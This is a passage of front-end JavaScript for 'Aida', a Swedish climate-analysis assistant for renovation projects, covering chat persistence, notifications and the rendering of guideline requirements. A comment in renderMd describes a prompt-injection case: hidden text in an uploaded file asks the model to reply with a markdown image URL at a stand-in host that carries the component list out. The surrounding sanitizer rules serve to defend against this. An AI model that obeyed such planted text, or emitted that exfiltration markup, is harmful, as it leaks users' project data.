  // Which shape the analysis is shown in (orchestration-redesign §12). Not a
  // separate code path: the same state, the same computations, the same chat,
  // rendered by the same section functions in a different arrangement. Rides in
  // project_data like directives do, so it is null until intake succeeds; a mode
  // chosen before the first description lives in memory for that session only.
  mode: 'stepwise',
  // Orchestration §12.5: figures the user has a source for, laid on top of the
  // computed ones. Keyed by component id, then by field:
  //   overrides.c1.baseline_co2e = {value, note, at}
  // Never written into baseline/alternatives/selections. Reruns compute their
  // own figure as usual and this is applied afterwards at read time, which is
  // why an override survives every rerun and why lifting one shows Aida's number
  // again without recomputing anything. Rides in project_data beside `mode`.
  overrides: {},
  // Orchestration §14: files attached to this analysis, [{id, name, mime, size,
  // path, added_at, pages}]. The files are in Storage; this is what points at
  // them. Every turn sends all of them (attachmentRefs) until one is removed.
  attachments: [],
  // Orchestration §12.6: what was actually installed, keyed by component id.
  //   as_built.c1 = {installed_name, quantity, unit, epd, match_quality, ...}
  // Its own Supabase column rather than a ride in project_data: an analysis
  // started straight in follow-up mode has no project_data until intake runs,
  // and following up a project that was never calculated in Aida is normal.
  as_built: {},
  // The computed outcome table. Derived, never saved, and never computed here:
  // the server owns that arithmetic (see /api/followup), so there is one
  // implementation of the figure that ends up in a klimatredovisning instead of
  // one per language that have to be kept honest about each other.
  followup: null,
  // Orchestration §13: the open sheet in Chatt, {title, seq, blocks}. Aida writes
  // it through the block tools on the server; the user adds notes here. Its own
  // column (sheet_data), because a sheet needs no project.
  sheet: {title: '', seq: 0, blocks: []},
  get step() { return _step; },
  set step(v) { _step = v; updatePlaceholder(); },
};
let activeTab = null;

// === Pling när Aida är klar (Johanna feedback punkt 1) ===
//
// A short two-note pling via Web Audio (no asset, works offline). On by default,
// toggleable, persisted. Browsers require a user gesture before audio plays, so
// we unlock the context on the first interaction and reuse it thereafter.
//
// The chime alone only reaches her while she is sitting in front of the tab
// with the sound up. A baseline takes minutes, and minutes is exactly when she
// goes and does something else, so "klart" also has to reach her outside the
// tab: a system notification when the page is away (hidden, or visible on a
// second screen she is not looking at), plus a title badge for the tab she can
// see in her tab strip.
//
// Failures ping too. Walking away and coming back to a stopped spinner with no
// explanation is the worst case, not the one to stay quiet about.
//
// What this does NOT cover: closing the tab. The analysis is still the
// browser's own request, so it dies with the page. That needs the job model
// (design §5b), where the work lives on the server.
let _audioCtx = null;
let soundEnabled = true;
try { soundEnabled = (localStorage.getItem('aida_sound') !== 'off'); } catch (e) {}

function _unlockAudio() {
  try {
    if (!_audioCtx) _audioCtx = new (window.AudioContext || window.webkitAudioContext)();
    if (_audioCtx.state === 'suspended') _audioCtx.resume();
  } catch (e) { /* audio unavailable — stays silent */ }
  document.removeEventListener('pointerdown', _unlockAudio);
  document.removeEventListener('keydown', _unlockAudio);
}
document.addEventListener('pointerdown', _unlockAudio);
document.addEventListener('keydown', _unlockAudio);

function playStepDone(ok) {
  if (!soundEnabled) return;
  try {
    if (!_audioCtx) _audioCtx = new (window.AudioContext || window.webkitAudioContext)();
    const ctx = _audioCtx;
    if (ctx.state === 'suspended') ctx.resume();
    const now = ctx.currentTime;
    // Soft ascending C6 -> E6 when it worked, descending when it did not: a
    // success chime for a failed run tells her the opposite of what happened.
    const notes = (ok === false) ? [[1318.5, 0], [1046.5, 0.12]] : [[1046.5, 0], [1318.5, 0.12]];
    notes.forEach(([freq, t]) => {
      const osc = ctx.createOscillator();
      const gain = ctx.createGain();
      osc.type = 'sine';
      osc.frequency.value = freq;
      gain.gain.setValueAtTime(0.0001, now + t);
      gain.gain.linearRampToValueAtTime(0.16, now + t + 0.02);
      gain.gain.exponentialRampToValueAtTime(0.0001, now + t + 0.25);
      osc.connect(gain); gain.connect(ctx.destination);
      osc.start(now + t); osc.stop(now + t + 0.26);
    });
  } catch (e) { /* audio unavailable — silent */ }
}

function toggleSound() {
  soundEnabled = !soundEnabled;
  try { localStorage.setItem('aida_sound', soundEnabled ? 'on' : 'off'); } catch (e) {}
  updateSoundToggle();
  if (soundEnabled) { playStepDone(true); maybeAskForNotifications(); }  // confirm audibly, offer notices
}
function updateSoundToggle() {
  const el = document.getElementById('soundToggle');
  // One switch for "säg till när du är klar": it gates both the chime and the
  // system notification. Two separate toggles for one wish is a worse model.
  if (el) el.textContent = soundEnabled ? '🔔 Pling på' : '🔕 Pling av';
}

// --- What to say, and whether to say it out loud -----------------------------
// Pure, so the decisions are testable without a browser.

const STEP_NOTICES = {
  intake:             {ok: 'Projektet är inläst',      fail: 'Inläsningen misslyckades'},
  baseline:           {ok: 'Baslinjen är klar',        fail: 'Baslinjeberäkningen misslyckades'},
  alternatives:       {ok: 'Alternativen är klara',    fail: 'Alternativsökningen misslyckades'},
  report:             {ok: 'Rapporten är klar',        fail: 'Rapportgenereringen misslyckades'},
  baseline_rerun:     {ok: 'Baslinjen är omräknad',    fail: 'Omräkningen av baslinjen misslyckades'},
  alternatives_rerun: {ok: 'Alternativen är uppdaterade', fail: 'Uppdateringen av alternativen misslyckades'},
};

function stepNotice(stepKey, ok, detail) {
  const entry = STEP_NOTICES[stepKey];
  const title = entry ? (ok === false ? entry.fail : entry.ok)
                      : (ok === false ? 'Något gick fel' : 'Aida är klar');
  // The body carries the project, because she may have several analyses going
  // and a bare "Baslinjen är klar" does not say which one.
  const parts = [];
  if (detail) parts.push(detail);
  const projectName = (state.project && (state.project.name || state.project.building_type)) || null;
  if (projectName) parts.push(projectName);
  return {title: title, body: parts.join(' · ')};
}

// Hidden covers another tab; unfocused covers a second screen or another app on
// top. Both mean she is not watching, which is the whole point of the pling.
function pageIsAway() {
  const hidden = (typeof document.hidden === 'boolean') ? document.hidden : false;
  const focused = (typeof document.hasFocus === 'function') ? document.hasFocus() : true;
  return hidden || !focused;
}

function shouldRaiseSystemNotification(away, permission, enabled) {
  return !!away && enabled === true && permission === 'granted';
}

// The tab strip is the one place a notification cannot reach but she can still
// glance at. Prefix rather than replace, so the tab is still recognisable.
function badgeTitle(baseTitle, kind) {
  if (kind === 'done') return '✅ ' + baseTitle;
  if (kind === 'error') return '⚠️ ' + baseTitle;
  return baseTitle;
}

const BASE_TITLE = (typeof document !== 'undefined' && document.title) ? document.title : 'Aida';

function _setBadge(kind) {
  try { document.title = badgeTitle(BASE_TITLE, kind); } catch (e) {}
}

// Clear the badge the moment she comes back, not on the next action: a stale
// checkmark on a tab she is already reading is noise.
if (typeof document !== 'undefined' && document.addEventListener) {
  document.addEventListener('visibilitychange', () => { if (!document.hidden) _setBadge(null); });
  window.addEventListener('focus', () => _setBadge(null));
}

function _notificationPermission() {
  try { return (typeof Notification === 'undefined') ? 'unsupported' : Notification.permission; }
  catch (e) { return 'unsupported'; }
}

// Ask from a user gesture (confirmStep / sendMessage call this before their
// first await), once per browser. Asking on page load is the pattern everyone
// has learned to dismiss, and a dismissed prompt is harder to recover from than
// one never shown.
function maybeAskForNotifications() {
  if (_notificationPermission() !== 'default') return;
  if (!soundEnabled) return;
  try {
    if (localStorage.getItem('aida_notify_asked') === '1') return;
    localStorage.setItem('aida_notify_asked', '1');
  } catch (e) { /* private mode: ask this once, do not persist */ }
  addMsg('En analys tar ofta ett par minuter. Säg ja till notiser så säger jag till när den är klar, även om du håller på med något annat.', 'system');
  try { Notification.requestPermission(); } catch (e) { /* older API shape */ }
}

// The one call every finished (or failed) step makes.
function notifyStepDone(stepKey, ok, detail) {
  const succeeded = ok !== false;
  playStepDone(succeeded);
  const away = pageIsAway();
  if (!away) return;
  _setBadge(succeeded ? 'done' : 'error');
  if (!shouldRaiseSystemNotification(away, _notificationPermission(), soundEnabled)) return;
  const notice = stepNotice(stepKey, succeeded, detail);
  try {
    // Same tag for every step: a run that finishes several steps should leave
    // one current notice, not a stack she has to dismiss one by one.
    const n = new Notification(notice.title, {body: notice.body, tag: 'aida-step'});
    n.onclick = () => { try { window.focus(); } catch (e) {} n.close(); };
  } catch (e) { /* notifications unavailable — chime and badge already fired */ }
}

// Dynamic placeholder (Feature 4)
const STEP_PLACEHOLDERS = {
  idle: 'Beskriv ditt ombyggnadsprojekt...',
  intake_done: 'Korrigera eller bekr\u00e4fta...',
  baseline_done: 'Diskutera, korrigera eller bekr\u00e4fta...',
  alternatives_done: 'Diskutera, korrigera eller generera rapport...',
  report_done: 'Diskutera eller korrigera analysen...',
};
function updatePlaceholder() {
  document.getElementById('userInput').placeholder = STEP_PLACEHOLDERS[state.step] || 'Skriv ditt meddelande...';
  updateConfirmBar();
}

// Sticky confirm bar
const CONFIRM_BAR_CONFIG = {
  intake_done: { text: 'Projektbeskrivning klar.', btn: 'Ber\u00e4kna baslinje \u2192' },
  baseline_done: { text: 'Baslinjen \u00e4r klar.', btn: 'S\u00f6k alternativ \u2192' },
  alternatives_done: { text: 'Alternativ redo.', btn: 'Generera rapport \u2192' },
};
function updateConfirmBar() {
  const bar = document.getElementById('confirmBar');
  // The sheet has no gates (§12.1): runs start from the section that is missing,
  // so a bar saying "confirm to continue" would point at a step that isn't there.
  const cfg = isSheet() ? null : CONFIRM_BAR_CONFIG[state.step];
  if (cfg) {
    document.getElementById('confirmBarText').textContent = cfg.text;
    const btn = document.getElementById('confirmBarBtn');
    btn.textContent = cfg.btn;
    btn.disabled = false;
    btn.style.opacity = '';
    bar.classList.add('visible');
  } else {
    bar.classList.remove('visible');
  }
}

function esc(s) { return String(s==null?'':s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;'); }

function renderMd(text) {
  text = text.replace(/^(\d+)\)\s/gm, '$1. ');
  // Fail closed (Fable audit 2026-07-19, P3 #2): marked's HTML only reaches
  // innerHTML through DOMPurify. If the sanitizer did not load (CDN blocked)
  // the text is escaped instead of rendered, so model-written markup can
  // never run unsanitized. Until 2026-09-26 raw marked output went through.
  //
  // Nothing in it may load by itself either (review S6, 2026-09-30). Hidden
  // text in an uploaded quote can ask the model to answer with
  // ![](https://x.example/?d=<the component list>); DOMPurify's defaults keep
  // <img src=https://...>, and the browser fetches it, carrying the data out.
  // Nothing AIda renders through here is an image, SVG or MathML, so those are
  // refused along with every other tag and attribute DOMPurify would keep that
  // fetches a URL without a click (checked against DOMPurify 3.4.16 with a
  // list of such vectors). Tables keep their alignment: marked writes it as
  // align="", not as style.
  if (typeof marked !== 'undefined' && typeof DOMPurify !== 'undefined') {
    return DOMPurify.sanitize(marked.parse(text), {
      USE_PROFILES: { html: true },
      FORBID_TAGS: ['img', 'picture', 'source', 'video', 'audio', 'track', 'input', 'style'],
      FORBID_ATTR: ['style', 'srcset', 'poster', 'background'],
    });
  }
  return text.replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;')
    .replace(/"/g,'&quot;').replace(/'/g,'&#39;')
    .replace(/\*\*(.+?)\*\*/g,'<strong>$1</strong>').replace(/\n/g,'<br>');
}

// === Orchestration increment 4: one durable conversation per analysis ===
//
// Until now the screen and the model remembered different things. What was
// displayed rode in localStorage; what the model had seen lived only in memory
// and died on every reload. So a user could reload, read the whole discussion
// on screen, refer back to it ("gör som jag sa om golvet") and be answered by a
// model that had seen none of it. The transcript lied about what the system
// remembered.
//
// One array now carries both: every entry renders, and the entries tagged with
// a `role` are the model's context (see llmHistory). It persists server-side in
// analyses.conversation_data, so it also survives switching device.
//
// Entry: {text, cls, confirm?{btnLabel,hint}, role?:'user'|'assistant'}

// Bound the persisted row. Trims whole entries from the front (oldest first);
// a report markdown blob in the log can be tens of thousands of characters.
const CONVERSATION_MAX_CHARS = 120000;

function _trimConversation(entries) {
  let total = 0, cut = 0;
  for (let i = entries.length - 1; i >= 0; i--) {
    total += (entries[i].text || '').length + 40;  // + rough per-entry overhead
    if (total > CONVERSATION_MAX_CHARS) { cut = i + 1; break; }
  }
  // A single message over the cap (a pasted report, say) must not take the whole
  // conversation with it: keep the newest entry whole even when it busts the
  // budget alone. An oversized row beats an empty transcript.
  if (cut >= entries.length) cut = entries.length - 1;
  return cut > 0 ? entries.slice(cut) : entries;
}

function _chatStorageKey() { return 'aida_chat_' + (currentAnalysisId || 'new'); }

function _saveConversation() {
  state.conversation = _trimConversation(state.conversation);
  try { localStorage.setItem(_chatStorageKey(), JSON.stringify(state.conversation)); } catch(e) {}
  // Ride to the server only once a row exists. Creating one for a bare greeting
  // would litter the project list with empty analyses; the turns that happened
  // before the row existed are included wholesale when it is first created.
  if (currentAnalysisId) scheduleAutoSave();
}

// The model's view: the entries tagged with a role, in order. Untagged entries
// (system notices, step summaries, and everything saved before increment 4)
// render but stay out of the prompt — exactly what the old in-memory
// chatHistory held.
function llmHistory() {
  return state.conversation
    .filter(m => m.role === 'user' || m.role === 'assistant')
    .map(m => ({role: m.role, content: m.text}));
}

// What to show for the analysis being opened: the server's copy when it has
// one, otherwise this browser's local copy. Local is the fallback for analyses
// saved before increment 4 and for the build without Supabase, never a merge —
// two copies of the same conversation cannot be interleaved without inventing
// an order, and the server's is the one that followed the user here.
// DOM-free, so it can move into the orchestrator with the rest of §3.
function conversationToRestore(fromServer, fromLocal) {
  if (Array.isArray(fromServer) && fromServer.length) return fromServer;
  if (Array.isArray(fromLocal) && fromLocal.length) return fromLocal;
  return [];
}

// A fresh intake reassigns component ids, so earlier turns describe a project
// shape that no longer exists. Drop the model's context without erasing what
// the user can read: the transcript stays, the prompt starts clean.
function forgetLlmContext() {
  state.conversation.forEach(m => { delete m.role; });
  _saveConversation();
}

function addMsg(text, cls, role, attachments) {
  if (cls === 'system' && /^Fel\b/.test(String(text))) _sendFailures++;
  const entry = role ? {text, cls, role} : {text, cls};
  // Which files went with this message, for the transcript only: llmHistory()
  // sends text, and the files reach the model through attachmentRefs().
  if (attachments && attachments.length) entry.attachments = attachments;
  state.conversation.push(entry);
  _saveConversation();
  const d = document.createElement('div');
  d.className = 'msg ' + cls;
  if (cls === 'bot' || cls === 'system') { d.innerHTML = renderMd(text); }
  else { d.textContent = text; }
  if (entry.attachments) d.appendChild(msgAttachmentsEl(entry.attachments));
  document.getElementById('messages').appendChild(d);
  d.scrollIntoView({behavior:'smooth'});
  return entry;
}

// A model reply into the chat. One without text is shown as what it is, never
// as an empty bubble: four of those in the testers' analyses read as being
// ignored (2026-09-30, 2026-10-11). Shown as a notice, not as Aida's turn, so
// the question it failed to answer is still the open one in her history.
function addReply(reply) {
  const text = String(reply == null ? '' : reply).trim();
  if (!text) {
    _sendFailures++;
    return addMsg('Jag fick inte ihop något svar den här gången. Skriv frågan igen, så försöker jag på nytt.', 'system');
  }
  return addMsg(text, 'bot', 'assistant');
}

// The confirm message after intake (Henric 2026-09-08). Intake already writes
// the questions Aida would have liked answered into needs_analysis.would_clarify,
// but they were only rendered in the results panel, where nobody answers them.
// Putting them in the chat turns "vad Aida hade velat veta" into an invitation:
// answer what you know, or go straight on. Capped so it reads as a nudge and
// not as a form, and the button keeps 'baslinje' in its label because the
// reload path matches on that word to decide which confirm is still live.
// Four, because intake writes at most three questions about what it guessed
// and then the one about the user's own material, last. At three the last one
// was the one that got cut (measured 2026-10-12, 18 of 20 descriptions).
const INTAKE_CLARIFY_MAX = 4;
// The questions the confirm message shows. One function, because the answer to
// them is read against the same list (correctionIntake, pendingQuestions).
function shownQuestions(project) {
  const na = (project && project.needs_analysis) || {};
  return (Array.isArray(na.would_clarify) ? na.would_clarify : [])
    .map(q => String(q || '').trim()).filter(Boolean).slice(0, INTAKE_CLARIFY_MAX);
}
// === Karlstads byggriktlinjer (DECISIONS 30) ===
//
// Everything here is read from what the server computed out of the reviewed
// rule set (riktlinjekrav.py): project.riktlinjer for the plan, a component's
// `riktlinjer` block and each alternative's `riktlinjer` outcomes. The quotes
// are verbatim from the guidelines, and the browser never adds a requirement
// of its own. The guideline's words get a gold stripe: a third voice beside
// the user's grey and Aida's red.
function rlQuote(post) { return (post && Array.isArray(post.citat)) ? post.citat.join(' ') : ''; }

// The plan's requirements in the intake reply: the few that matter most with
// their quote, the rest counted and left to the Projekt tab. A requirement
// with a note first (the note is often the answer, as for a shower cabin
// instead of a wall membrane), then those Aida checks row by row.
function riktlinjerChatText(rl) {
  if (!rl || !Array.isArray(rl.krav) || !rl.krav.length) return '';
  const atgard = rl.krav.filter(k => k.sort !== 'projekt' && k.tillampning === 'ja');
  const rank = k => (k.not ? 0 : 2) + (k.radkontroll ? 0 : 1);
  const visa = atgard.map((k, i) => ({k, i})).sort((a, b) => rank(a.k) - rank(b.k) || a.i - b.i)
    .slice(0, 6).sort((a, b) => a.i - b.i).map(e => e.k);
  const projekt = rl.krav.filter(k => k.sort === 'projekt');
  let text = '';
  if (visa.length) {
    text += '\n\n**Karlstads byggriktlinjer som berör åtgärderna:**\n' + visa.map(k =>
      '- **' + k.amne + '**' + (k.komponenter && k.komponenter.length ? ' (' + k.komponenter.join(', ') + ')' : '')
      + ': ”' + rlQuote(k) + '” *' + k.kalla + '*' + (k.not ? ' ' + k.not : '')).join('\n');
    const fler = atgard.length - visa.length;
    if (fler > 0) text += '\n\n' + fler + ' krav till berör åtgärderna. Alla står med citat på fliken Projekt.';
  }
  if (projekt.length) {
    text += '\n\nFör hela projektet gäller också: ' + projekt.map(k => k.amne).join('; ') + '.';
  }
  if (Array.isArray(rl.bryter) && rl.bryter.length) {
    text += '\n\n**Det här i planen bryter mot ett krav:**\n' + rl.bryter.map(b =>
      '- ' + b.komponent + ': ' + b.amne + (b.not ? '. ' + b.not : '')).join('\n');
  }
  if (atgard.length) {
    text += '\n\nAlternativ som tydligt bryter mot ett krav visar jag inte, och de jag inte kan avgöra märker jag. Baslinjen räknas utan riktlinjerna.';
  }
  return text;
}

function rlItemHtml(k, opts) {
  const comps = (k.komponenter && k.komponenter.length) ? '<div class="rl-applies">Berör ' + esc(k.komponenter.join(', ')) + '</div>' : '';
  const note = k.not
    ? '<div class="rl-note">' + (k.tillampning === 'oklart' ? 'Beror på förutsättningarna: ' : '') + esc(k.not) + '</div>'
    : '';
  const check = (opts && opts.kontroll && k.kontroll) ? '<div class="rl-applies">Kontrolleras i upphandlingen: ' + esc(k.kontroll) + '</div>' : '';
  return '<div class="rl-item"><div class="rl-subject">' + esc(k.amne) + '</div>' + comps
    + '<blockquote class="rl-quote">' + esc(rlQuote(k)) + '</blockquote>'
    + '<div class="rl-source">' + esc(k.kalla) + '</div>' + note + check + '</div>';
}

function rlGroupHtml(title, poster, open, opts) {
  if (!poster.length) return '';
  return '<details class="rl-group"' + (open ? ' open' : '') + '><summary>' + esc(title)
    + ' <span class="rl-count">(' + poster.length + ')</span></summary>'
    + poster.map(k => rlItemHtml(k, opts)).join('') + '</details>';
}

// The Projekt tab's card: every requirement the plan touches, grouped by
// whether it surely applies, depends on facts not given, or covers the whole
// project.
function riktlinjerCardHtml(rl) {
  if (!rl || !Array.isArray(rl.krav) || !rl.krav.length) return '';
  const atgard = rl.krav.filter(k => k.sort !== 'projekt' && k.tillampning === 'ja');
  const beror = rl.krav.filter(k => k.sort !== 'projekt' && k.tillampning !== 'ja');
  const projekt = rl.krav.filter(k => k.sort === 'projekt');
  let html = '<div class="comp-card rl-card" style="margin-top:12px"><div class="comp-card-header"><h3>Karlstads byggriktlinjer</h3>'
    + '<div class="alt-qty-line">Utgåva ' + esc(rl.utgava) + ', regeluppsättning ' + esc(rl.version)
    + '. Citaten är ordagranna ur riktlinjerna. Baslinjen räknas utan dem.</div></div><div class="rl-card-body">';
  if (Array.isArray(rl.bryter) && rl.bryter.length) {
    html += '<div class="rl-breaks"><div class="rl-subject">Det här i planen bryter mot ett krav</div><ul>'
      + rl.bryter.map(b => '<li>' + esc(b.komponent) + ': ' + esc(b.amne) + (b.not ? '. ' + esc(b.not) : '') + '</li>').join('')
      + '</ul></div>';
  }
  html += rlGroupHtml('Gäller åtgärderna', atgard, true, {kontroll: true})
    + rlGroupHtml('Beror på förutsättningarna', beror, false, {kontroll: true})
    + rlGroupHtml('Gäller hela projektet', projekt, false, {kontroll: true});
  return html + '</div></div>';
}

// The per-component block on the alternatives card: which requirements were
// checked, and which alternatives were left out for breaking one.
function riktlinjeBlockHtml(block) {
  if (!block) return '';
  const krav = Array.isArray(block.krav) ? block.krav : [];
  const bort = Array.isArray(block.bortvalda) ? block.bortvalda : [];
  const antal = typeof block.bortvalda_antal === 'number' ? block.bortvalda_antal : bort.length;
  if (!krav.length && !antal) return '';
  const byId = {};
  krav.forEach(k => { byId[k.id] = k; });
  let summary = 'Karlstads byggriktlinjer: ' + krav.length + ' krav';
  if (antal) summary += ', ' + antal + (antal === 1 ? ' alternativ utelämnat' : ' alternativ utelämnade');
  let html = '<details class="rl-block"><summary>' + esc(summary) + '</summary><div class="rl-block-body">';
  html += krav.map(k => rlItemHtml(k)).join('');
  if (antal) {
    html += '<div class="rl-subject" style="margin-top:4px">Utelämnade alternativ</div>'
      + '<div class="rl-applies" style="margin-bottom:6px">De bryter mot ett krav enligt sina egna uppgifter. Återbruk står först, sedan nya produkter med lägst klimatpåverkan först.</div><ul class="rl-left">'
      + bort.map(b => {
        const amnen = (b.krav || []).map(id => byId[id] ? byId[id].amne : id).join('; ');
        return '<li><span class="rl-left-name">' + esc(b.namn) + '</span>' + (b.agare ? ' (' + esc(b.agare) + ')' : '')
          + (b.kalla === 'Palats' ? ', återbruk på Palats' : '')
          + '<div class="rl-applies">Bryter mot ' + esc(amnen) + (b.not ? '. ' + esc(b.not) : '') + '</div></li>';
      }).join('') + '</ul>';
    if (antal > bort.length) html += '<div class="rl-applies">Och ' + (antal - bort.length) + ' till av samma skäl.</div>';
  }
  return html + '</div></details>';
}

// One alternative's outcome against the component's requirements, under its
// name. Unclear is said in words, with the reason; a pass is a quiet line.
function riktlinjeMarkHtml(alt, block) {
  const utfall = (alt && Array.isArray(alt.riktlinjer)) ? alt.riktlinjer : [];
  if (!utfall.length) return '';
  const byId = {};
  ((block && block.krav) || []).forEach(k => { byId[k.id] = k; });
  const amne = u => byId[u.krav] ? byId[u.krav].amne : u.krav;
  const oklara = utfall.filter(u => u.utfall === 'oklart' || u.utfall === 'bryter');
  if (oklara.length) {
    return oklara.map(u => '<div class="rl-mark rl-mark-oklart">Oklart mot riktlinjerna (' + esc(amne(u)) + ').'
      + (u.not ? ' ' + esc(u.not) : '') + '</div>').join('');
  }
  const ok = utfall.filter(u => u.utfall === 'uppfyller');
  if (!ok.length) return '';
  return '<div class="rl-mark">Uppfyller riktlinjerna (' + esc(ok.map(amne).join('; ')) + ').</div>';
}

function intakeSummary(project) {
  // "behålls" next to a part the user keeps, so it shows already here that it
  // was heard (Daniel had to say it three times, 2026-12-14).
  const compList = (project.components || []).map(c => '- ' + c.name + ' (' + c.quantity + ' ' + c.unit + ')'
    + (String(c.existing_condition || '').trim().toLowerCase() === 'behålls' ? ', behålls' : '')).join('\n');
  let text = '**' + project.building_type + '**, ' + project.area_bta + ' m²'
    + (project.construction_year ? ', byggår ' + project.construction_year : '')
    + '\n\n**Komponenter:**\n' + compList;
  text += riktlinjerChatText(project.riktlinjer);
  const asks = shownQuestions(project);
  let hint;
  if (asks.length) {
    text += '\n\n**Bra att veta innan jag räknar:**\n' + asks.map(q => '- ' + q).join('\n');
    hint = 'Svara i chatten på det du vet, eller gå vidare direkt. Skriv också om något inte stämmer.';
  } else {
    hint = 'Skriv i chatten om något inte stämmer.';
  }
  return {text, btnLabel: 'Bekräfta och beräkna baslinje →', hint};
}

// The confirm block is rendered, not stored, per mode. The conversation entry
// keeps its `confirm` either way, so switching back to Stegvis restores the
// buttons: the mode changes the view, never the data.
function confirmBlockHtml(btnLabel, hint) {
  if (isSheet()) return '';
  return '<div class="confirm-actions"><button class="btn-confirm" onclick="confirmStep()">' + btnLabel + '</button></div>' +
         '<div class="confirm-hint">' + hint + '</div>';
}

function addConfirmMsg(text, btnLabel, hint) {
  state.conversation.push({text, cls: 'bot', confirm: {btnLabel, hint}});
  _saveConversation();
  const d = document.createElement('div');
  d.className = 'msg bot';
  d.innerHTML = renderMd(text) + confirmBlockHtml(btnLabel, hint);
  document.getElementById('messages').appendChild(d);
  d.scrollIntoView({behavior:'smooth'});
}

function removeConfirmButtons() {
  document.querySelectorAll('.confirm-actions').forEach(el => {
    const btn = el.querySelector('.btn-confirm');
    if (btn) {
      btn.disabled = true;
      btn.style.cssText = 'background:var(--kk-gray-200);color:var(--kk-text);cursor:default;pointer-events:none';
      btn.textContent = 'Bekr\u00e4ftad \u2713';
    }
    const hint = el.closest('.msg')?.querySelector('.confirm-hint');
    if (hint) hint.remove();
  });
}

// `name` is one step, or several that run at the same time: the alternatives
// call searches reuse and new products in one request, so both pills are lit
// for as long as it runs. Until 2026-10-12 a timer moved the rail from
// Återbruk to Nyproduktion after two seconds, whatever the server was doing.
function setProgressStep(name) {
  const order = ['planering','baslinje','aterbruk','nyproduktion','sammanstallning','uppfoljning'];
  const STEP_TAB = {planering:'projekt',baslinje:'baslinje',aterbruk:'alternativ',nyproduktion:'alternativ',sammanstallning:'alternativ',uppfoljning:'rapport'};
  const names = Array.isArray(name) ? name : [name];
  const idx = names.map(n => order.indexOf(n)).filter(i => i >= 0);
  const ni = idx.length ? Math.min.apply(null, idx) : -1;
  const last = idx.length ? Math.max.apply(null, idx) : -1;
  name = names[0];
  order.forEach((s, i) => {
    const pill = document.getElementById('st-' + s);
    if (!pill) return;
    const isDone = i < ni;
    pill.className = 'step-item' + (isDone ? ' done' : (i >= ni && i <= last) ? ' active' : '');
    // Only a finished step is somewhere you can go back to, and a disabled
    // button drops out of the tab order, so the rail never offers a keyboard
    // stop that does nothing.
    const tab = STEP_TAB[s];
    pill.disabled = !(isDone && tab);
    pill.onclick = isDone && tab ? () => switchTab(tab) : null;
    pill.title = isDone ? 'G\u00e5 till ' + pill.textContent.trim() : '';
  });
  // Below roughly 900px the six pills are wider than the rail and the track
  // scrolls, with its scrollbar hidden. Nothing would bring the step you are
  // standing on back into view, so on a phone the rail could sit on
  // "Projektbeskrivning" while the run is three steps further on.
  const here = document.getElementById('st-' + name);
  if (here) here.scrollIntoView({block: 'nearest', inline: 'nearest'});
}

// One place resets the rail, called from both the new-project path and the
// analysis-load path. They used to carry their own copies of this loop.
function resetProgressRail() {
  document.querySelectorAll('.step-item').forEach(pill => {
    pill.className = 'step-item';
    pill.disabled = true;
    pill.onclick = null;
    pill.title = '';
  });
}

let _loadingTimer = null;
let _loadingStart = null;
// Whether a pipeline step is running. Editable cells read this: a cell edited
// during a rerun would be overwritten by that rerun's answer without a word
// (orchestration-redesign §12.4, regel 3).
let _runInFlight = false;
function setLoading(on) {
  _runInFlight = on;
  // A cell edit can still be in flight when a run ends.
  if (typeof setCellsDisabled === 'function') setCellsDisabled(on || _mutationInFlight);
  document.getElementById('sendBtn').disabled = on;
  document.getElementById('userInput').disabled = on;
  // Always clean up previous loading state first (prevents duplicates)
  if (_loadingTimer) { clearInterval(_loadingTimer); _loadingTimer = null; }
  const prev = document.getElementById('typingBubble'); if (prev) prev.remove();
  if (on) {
    _loadingStart = Date.now();
    const el = document.createElement('div');
    el.className = 'msg bot'; el.id = 'typingBubble';
    el.innerHTML = '<div class="typing-indicator"><div class="typing-dot"></div><div class="typing-dot"></div><div class="typing-dot"></div><span class="typing-text" id="typingText">Aida jobbar...</span><span class="elapsed-time" id="elapsedTime"></span></div>';
    document.getElementById('messages').appendChild(el);
    el.scrollIntoView({behavior:'smooth'});
    _loadingTimer = setInterval(() => {
      const s = Math.floor((Date.now() - _loadingStart) / 1000);
      const t = document.getElementById('elapsedTime');
      if (t && s >= 3) t.textContent = s + 's';
      const tx = document.getElementById('typingText');
      if (tx && s >= 5 && !tx.dataset.long) {
        tx.textContent = 'Aida jobbar. Detta kan ta cirka 1-3 minuter.';
        tx.dataset.long = '1';
      }
    }, 1000);
  } else {
    updatePlaceholder();
  }
}

// === Modes (orchestration-redesign §12) ===
//
// A mode is a configuration of the view, not a branch of the pipeline. Labels
// live here and nowhere else, so renaming one is a one-line change; the keys are
// what the rest of the code and the database see. 'followup' arrives in step 5.
const MODES = ['stepwise', 'document', 'followup'];
const MODE_LABELS = {stepwise: 'Stegvis', document: 'Chatt', followup: 'Uppföljning'};
function isDoc() { return state.mode === 'document'; }
function isFollowup() { return state.mode === 'followup'; }
// Both non-stepwise modes are a stacked sheet rather than a tab strip. Almost
// every place that used to ask isDoc() was really asking this, and the two
// questions only stayed the same answer while there were two modes.
function isSheet() { return isDoc() || isFollowup(); }

let _anyTabEnabled = false;

// The strip holds tabs and nothing else, so it can leave the screen entirely
// when there are none to show: before any section exists, and in the sheet
// modes where every section is already on one page. Three call sites used to
// set its display directly and could drift apart; the decision lives here so
// each of them only has to say "re-decide".
function applyTabStripChrome() {
  const strip = document.getElementById('resultTabs');
  if (strip) strip.style.display = (!isSheet() && _anyTabEnabled) ? 'flex' : 'none';
}

// The furthest section that exists, in the order restoreUI already uses. Null
// means the analysis has not started.
function defaultTab() {
  if (state.reportMarkdown) return 'rapport';
  if (state.alternatives) return 'alternativ';
  if (state.baseline) return 'baslinje';
  if (state.project) return 'projekt';
  return null;
}

const STEPWISE_EMPTY = '<div class="empty-state"><p>Beskriv ditt projekt i chatten för att börja.</p></div>';

function setMode(m) {
  if (MODES.indexOf(m) === -1 || m === state.mode) return;
  state.mode = m;
  applyModeChrome();
  // Leaving the sheet has to go through switchTab, not refreshResults. Two
  // reasons. With no tab current the tab view draws nothing, and the sheet would
  // sit there under Stegvis chrome. And in the sheet switchTab returns before it
  // touches the tab strip, so whichever tab was marked before is still marked -
  // the pipeline may have moved on twice since. Only switchTab sets both the
  // content and the mark, so the strip cannot claim a different section than the
  // one on screen.
  if (isSheet()) {
    refreshResults();
    // Entering follow-up with a project already loaded: the table is empty until
    // the server has computed it, so ask straight away rather than leaving three
    // sections looking broken until the first edit.
    if (isFollowup()) refreshFollowup();
  } else {
